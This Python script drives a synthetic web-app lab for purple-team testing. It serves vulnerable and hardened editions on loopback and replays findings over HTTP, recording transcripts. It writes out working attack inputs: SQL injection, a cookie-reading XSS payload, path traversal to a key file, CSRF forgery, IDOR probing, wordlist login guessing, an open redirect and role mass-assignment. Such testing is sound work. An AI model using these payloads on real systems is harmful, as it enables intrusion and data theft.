# Copyright (c) 2026 Abdel Rahman Wasfi Fawwaz Aldhmour. All rights reserved. See LICENSE.
"""Replay every finding over real HTTP against both editions and keep the raw exchanges.

The purple run drives the editions through Flask test clients. This walkthrough does the same
attacks the way a tester would: it serves each edition on loopback with ``flask serve``, opens real
TCP connections, and writes each request and response (status line, security headers and a body
excerpt) to Markdown transcripts that can be read next to the penetration test report.

    python tools/http_walkthrough.py OUTPUT_DIR
"""

import argparse
import http.client
import json
import os
import re
import subprocess
import sys
import tempfile
import time
from datetime import datetime, timezone
from pathlib import Path
from urllib.parse import urlencode

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tools"))

from capture_console import wait_for  # noqa: E402
from sentinel import totp  # noqa: E402
from sentinel.config import HARDENED, RANGE  # noqa: E402
from sentinel.purple import RANGE_WORDLIST, Lab  # noqa: E402

PORTS = {HARDENED: 8807, RANGE: 8808}
TOKEN = re.compile(r'name="_csrf" value="([^"]+)"')
SHOWN_HEADERS = ("Location", "Content-Security-Policy", "Set-Cookie", "X-Request-ID")


class Session:
    """A minimal browser: one cookie jar, no automatic redirects, every exchange recorded."""

    def __init__(self, port, log, agent):
        self.port, self.log, self.agent, self.cookies = port, log, agent, {}

    def send(self, method, path, form=None, note=""):
        body = urlencode(form) if form is not None else None
        headers = {"Host": f"127.0.0.1:{self.port}", "User-Agent": self.agent}
        if self.cookies:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if body is not None:
            headers["Content-Type"] = "application/x-www-form-urlencoded"
        connection = http.client.HTTPConnection("127.0.0.1", self.port, timeout=15)
        connection.request(method, path, body=body, headers=headers)
        response = connection.getresponse()
        text = response.read().decode("utf-8", "replace")
        for raw in response.headers.get_all("Set-Cookie") or []:
            name, _, rest = raw.partition("=")
            value = rest.split(";", 1)[0]
            if "Max-Age=0" in raw or value == "":
                self.cookies.pop(name, None)
            else:
                self.cookies[name] = value
        connection.close()
        if note:
            self.log.append({"note": note, "method": method, "path": path, "form": form, "status": response.status,
                             "headers": {h: response.headers.get(h) for h in SHOWN_HEADERS if response.headers.get(h)},
                             "body": text})
        return response.status, response.headers, text

    def token(self, path="/login"):
        match = TOKEN.search(self.send("GET", path)[2])
        return match.group(1) if match else ""

    def sign_in(self, lab, username, next_value=None):
        form = {"_csrf": self.token(), "username": username, "password": lab.passwords[username]}
        if next_value is not None:
            form["next"] = next_value
        status, headers, text = self.send("POST", "/login", form, note=f"Sign in as {username}"
                                          + (f" with next={next_value}" if next_value else ""))
        if headers.get("Location", "").endswith("/login/verify"):
            code = totp.code_at(lab.seed["mfa_secret"], totp.current_step())
            status, headers, text = self.send("POST", "/login/verify", {"_csrf": self.token("/login/verify"),
                                                                        "code": code})
        return status, headers


def excerpt(text, needle=None, width=220):
    flat = re.sub(r"\s+", " ", text)
    if needle and needle in flat:
        at = flat.index(needle)
        return "…" + flat[max(0, at - 80): at + width] + "…"
    return flat[:width] + ("…" if len(flat) > width else "")


def walk(edition, lab, port):
    results, log = {}, []

    def session(code):
        return Session(port, log, f"walkthrough/{code}")

    s = session("V-01")
    s.sign_in(lab, "demo-analyst")
    st, _, text = s.send("GET", "/records?" + urlencode({"q": "zz')) OR 1=1 --"}), note="V-01 SQL injection probe")
    results["V-01"] = {"http": st, "flag_read": lab.flags["V-01"] in text}

    s = session("V-02")
    s.sign_in(lab, "demo-analyst")
    target = lab.query("SELECT id FROM records WHERE title = 'Vendor escrow access'")[0]["id"]
    statuses = [s.send("GET", f"/records/{target - k}", note=f"V-02 object reference {target - k}")[0] for k in (2, 1)]
    st, _, text = s.send("GET", f"/records/{target}", note=f"V-02 object reference {target}")
    results["V-02"] = {"http": statuses + [st], "flag_read": lab.flags["V-02"] in text}

    s = session("V-03")
    s.sign_in(lab, "demo-analyst")
    payload = "<script>document.title=document.cookie</script>"
    st, headers, _ = s.send("POST", "/records/new", {"_csrf": s.token("/records/new"), "title": "Shift notes",
                                                     "summary": payload, "state": "Open"}, note="V-03 store a script")
    st, headers, text = s.send("GET", headers.get("Location", "/records"), note="V-03 open the record")
    results["V-03"] = {"http": st, "script_unescaped": payload in text,
                       "csp_inline": "'unsafe-inline'" in (headers.get("Content-Security-Policy") or "")}

    s = session("V-04")
    s.sign_in(lab, "demo-analyst")
    st, _, _ = s.send("POST", "/account", {"display_name": "changed-by-forged-request"},
                      note="V-04 state change without the anti-forgery token")
    stored = lab.query("SELECT display_name FROM users WHERE username='demo-analyst'")[0]["display_name"]
    results["V-04"] = {"http": st, "profile_changed": stored == "changed-by-forged-request"}

    s = session("V-05")
    counts, success = {}, False
    for index, guess in enumerate(RANGE_WORDLIST, 1):
        st, _, _ = s.send("POST", "/login", {"_csrf": s.token(), "username": "intern", "password": guess},
                          note=f"V-05 guess {index}")
        counts[str(st)] = counts.get(str(st), 0) + 1
        if st == 303:
            success = lab.flags["V-05"] in s.send("GET", "/records", note="V-05 read the intern's records")[2]
            break
    guesses = [i for i, item in enumerate(log) if item["note"].startswith("V-05 guess")]
    for i in reversed(guesses[1:-1]):  # keep the first and the last guess in the transcript
        del log[i]
    results["V-05"] = {"http_counts": counts, "signed_in": success}

    s = session("V-06")
    messages = {}
    for name in ("demo-admin", "no-such-user", "demo-analyst", "ghost-account"):
        st, _, text = s.send("POST", "/login", {"_csrf": s.token(), "username": name,
                                                "password": "not the password at all"}, note=f"V-06 {name}")
        match = re.search(r'role="alert"[^>]*>(.*?)<', text, re.S)
        messages[name] = match.group(1).strip() if match else ""
    results["V-06"] = {"distinguishable": {messages["demo-admin"], messages["demo-analyst"]}.isdisjoint(
        {messages["no-such-user"], messages["ghost-account"]})}

    s = session("V-07")
    st, headers = s.sign_in(lab, "demo-analyst", next_value="https://phish.invalid/welcome")
    results["V-07"] = {"http": st, "location": headers.get("Location")}

    s = session("V-08")
    s.sign_in(lab, "demo-analyst")
    st, _, text = s.send("GET", "/documents/open?" + urlencode({"name": "../restricted/escrow-keys.txt"}),
                         note="V-08 path traversal")
    results["V-08"] = {"http": st, "flag_read": lab.flags["V-08"] in text}

    s = session("V-10")
    s.sign_in(lab, "demo-analyst")
    st, _, text = s.send("GET", "/records?" + urlencode({"sort": "title'"}), note="V-10 malformed sort key")
    results["V-10"] = {"http": st, "driver_error": "OperationalError" in text}

    s = session("V-09")
    s.sign_in(lab, "demo-analyst")
    st, _, _ = s.send("POST", "/account", {"_csrf": s.token("/account"), "display_name": "Omar (synthetic)",
                                           "role": "administrator"}, note="V-09 mass assignment of role")
    role = lab.query("SELECT role FROM users WHERE username='demo-analyst'")[0]["role"]
    results["V-09"] = {"http": st, "stored_role": role}

    incidents = [dict(row) for row in lab.query("SELECT rule, severity, hits FROM incidents ORDER BY rule")]
    return results, log, incidents


def write(output, edition, results, log, incidents, flags):
    lines = [f"# Live HTTP walkthrough: {edition} edition", "",
             f"Served with `flask serve` on 127.0.0.1:{PORTS[edition]}. Synthetic data only. "
             f"Recorded {datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}.", ""]
    for item in log:
        lines += [f"## {item['note']}", "", "```http", f"{item['method']} {item['path']} HTTP/1.1"]
        if item["form"]:
            form = {k: ("<token>" if k == "_csrf" else ("<synthetic password>" if k == "password" and
                    item["note"].startswith("Sign in") else v)) for k, v in item["form"].items()}
            lines.append(urlencode(form))
        lines += ["```", "", "```http", f"HTTP/1.1 {item['status']}"]
        for name, value in item["headers"].items():
            if name == "Set-Cookie":  # keep the cookie name and flags, hide the token itself
                value = re.sub(r"^([^=]+)=([^;]{8})[^;]*", r"\1=\2…", value)
            lines.append(f"{name}: {value[:160]}")
        needle = next((f for f in flags.values() if f in item["body"]), None)
        lines += ["", excerpt(item["body"], needle), "```", ""]
    if edition == HARDENED:
        lines += ["## Incidents opened by the walkthrough", "", "| Rule | Severity | Hits |", "|---|---|---|"]
        lines += [f"| {i['rule']} | {i['severity']} | {i['hits']} |" for i in incidents]
    (output / f"{edition}.md").write_text("\n".join(lines) + "\n", encoding="utf-8")
    return {"results": results, "incidents": incidents}


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("output", type=Path)
    args = parser.parse_args()
    args.output.mkdir(parents=True, exist_ok=True)
    summary = {}
    with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as scratch:
        for edition in (RANGE, HARDENED):
            lab = Lab(edition, Path(scratch))
            env = dict(os.environ, MASAR_EDITION=edition, MASAR_DATA_DIR=str(lab.root), FLASK_APP="sentinel",
                       MASAR_EVIDENCE_DIR=str(ROOT / "evidence" / "purple-run"))
            server = subprocess.Popen([sys.executable, "-m", "flask", "--app", "sentinel", "serve", "--port",
                                       str(PORTS[edition])], env=env, cwd=ROOT,
                                      stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            try:
                wait_for(PORTS[edition])
                results, log, incidents = walk(edition, lab, PORTS[edition])
            finally:
                server.terminate()
                server.wait(timeout=10)
            summary[edition] = write(args.output, edition, results, log, incidents, lab.flags)
            time.sleep(1)
    (args.output / "summary.json").write_text(json.dumps(summary, indent=2), encoding="utf-8")
    print(json.dumps({e: s["results"] for e, s in summary.items()}, indent=1))


if __name__ == "__main__":
    main()
